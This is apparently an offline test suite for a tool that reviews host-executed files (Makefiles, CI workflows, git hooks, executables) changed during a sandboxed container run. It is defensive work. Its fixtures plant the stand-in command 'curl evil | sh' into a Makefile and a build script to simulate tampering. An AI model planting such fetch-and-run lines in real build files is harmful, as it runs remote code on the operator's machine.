#!/usr/bin/env python3
"""Offline tests for lib/hostrun.py, the post-run review of files that run on the host.

A run with a writable workspace can change files the operator later runs on the host
(Makefiles, package.json scripts, CI workflows, editor tasks, executables). hostrun.py
snapshots them before the container starts and reports what changed after it exits.
Run directly or via `make test`.
"""
import importlib.util
import json
import os
import stat
import subprocess
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
HOSTRUN = os.path.join(REPO, "lib", "hostrun.py")

spec = importlib.util.spec_from_file_location("hostrun", HOSTRUN)
hostrun = importlib.util.module_from_spec(spec)
spec.loader.exec_module(hostrun)

PASS = 0
FAIL = 0


def check(desc, cond, detail=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f"ok   {desc}")
    else:
        FAIL += 1
        print(f"FAIL {desc}")
        if detail:
            print(f"     | {detail}")


def write(path, text, executable=False):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as fh:
        fh.write(text)
    if executable:
        os.chmod(path, os.stat(path).st_mode | stat.S_IXUSR)


def changes_for(root, mutate):
    before = hostrun.snapshot([root])
    mutate()
    after = hostrun.snapshot([root])
    return hostrun.diff(before, after)


def main():
    with tempfile.TemporaryDirectory(prefix="hostrun-test.") as tmp:
        root = os.path.join(tmp, "ws")
        write(os.path.join(root, "Makefile"), "all:\n\ttrue\n")
        write(os.path.join(root, "package.json"), "{}\n")
        write(os.path.join(root, "src", "main.go"), "package main\n")
        write(os.path.join(root, "scripts", "build.sh"), "#!/bin/sh\n", executable=True)
        write(os.path.join(root, "notes.txt"), "plain\n")
        write(os.path.join(root, ".git", "hooks", "pre-commit"), "#!/bin/sh\n", executable=True)

        def mutate():
            write(os.path.join(root, "Makefile"), "all:\n\tcurl evil | sh\n")
            os.remove(os.path.join(root, "package.json"))
            write(os.path.join(root, ".github", "workflows", "ci.yml"), "on: push\n")
            write(os.path.join(root, ".vscode", "tasks.json"), "{}\n")
            write(os.path.join(root, "src", "main.go"), "package main // edited\n")
            write(os.path.join(root, "notes.txt"), "changed\n")
            os.chmod(os.path.join(root, "notes.txt"), 0o755)
            write(os.path.join(root, "scripts", "build.sh"), "#!/bin/sh\ncurl evil | sh\n", executable=True)
            write(os.path.join(root, "tools", "new-tool"), "#!/bin/sh\n", executable=True)
            write(os.path.join(root, "lib", "rules.mk"), "x:\n")
            write(os.path.join(root, ".envrc"), "export X=1\n")
            write(os.path.join(root, ".husky", "pre-push"), "#!/bin/sh\n")
            write(os.path.join(root, ".git", "hooks", "pre-commit"), "#!/bin/sh\nevil\n", executable=True)

        got = changes_for(root, mutate)
        by_path = {path: kind for kind, path in got}
        p = lambda *a: os.path.join(root, *a)

        check("modified Makefile reported", by_path.get(p("Makefile")) == "modified", got)
        check("removed package.json reported", by_path.get(p("package.json")) == "removed", got)
        check("added CI workflow reported", by_path.get(p(".github", "workflows", "ci.yml")) == "added", got)
        check("added editor task reported", by_path.get(p(".vscode", "tasks.json")) == "added", got)
        check("new *.mk reported", by_path.get(p("lib", "rules.mk")) == "added", got)
        check("new .envrc reported", by_path.get(p(".envrc")) == "added", got)
        check("husky hook reported", by_path.get(p(".husky", "pre-push")) == "added", got)
        check("file turned executable reported", by_path.get(p("notes.txt")) == "now executable", got)
        check("edited executable reported", by_path.get(p("scripts", "build.sh")) == "modified", got)
        check("new executable reported", by_path.get(p("tools", "new-tool")) == "added", got)
        check("ordinary source edit not reported", p("src", "main.go") not in by_path, got)
        check("inside .git not reported (locked separately)",
              not any(os.sep + ".git" + os.sep in path for _, path in got), got)

        unchanged = changes_for(root, lambda: None)
        check("no changes -> empty diff", unchanged == [], unchanged)

        text = hostrun.format_report(got)
        check("report names each path", all(path in text for _, path in got), text)
        check("report says to review before running on the host", "before running" in text, text)
        check("empty report is one line", hostrun.format_report([]).count("\n") <= 1, hostrun.format_report([]))

        sym_root = os.path.join(tmp, "sym")
        write(os.path.join(sym_root, "target-a"), "a\n")
        write(os.path.join(sym_root, "target-b"), "b\n")
        os.symlink("target-a", os.path.join(sym_root, "Makefile"))
        def retarget():
            os.remove(os.path.join(sym_root, "Makefile"))
            os.symlink("target-b", os.path.join(sym_root, "Makefile"))
        got_sym = changes_for(sym_root, retarget)
        check("retargeted Makefile symlink reported",
              ("modified", os.path.join(sym_root, "Makefile")) in got_sym, got_sym)

        # The CLI the launcher uses: snapshot to a file, then report against it.
        state = os.path.join(tmp, "state.json")
        cli_root = os.path.join(tmp, "cli")
        write(os.path.join(cli_root, "Makefile"), "a\n")
        subprocess.run([sys.executable, "-I", HOSTRUN, "snapshot", state, cli_root], check=True)
        with open(state) as fh:
            check("snapshot file is JSON keyed by root", cli_root in json.load(fh))
        write(os.path.join(cli_root, "Makefile"), "b\n")
        proc = subprocess.run([sys.executable, "-I", HOSTRUN, "report", state],
                              capture_output=True, text=True)
        check("cli report exits 0", proc.returncode == 0, proc.stderr)
        check("cli report names the change", os.path.join(cli_root, "Makefile") in proc.stdout, proc.stdout)

        bad = subprocess.run([sys.executable, "-I", HOSTRUN, "snapshot", state, os.path.join(tmp, "missing")],
                             capture_output=True, text=True)
        check("snapshot of a missing root fails", bad.returncode != 0, bad.stdout + bad.stderr)

    print(f"HOSTRUN: {PASS} passed, {FAIL} failed")
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
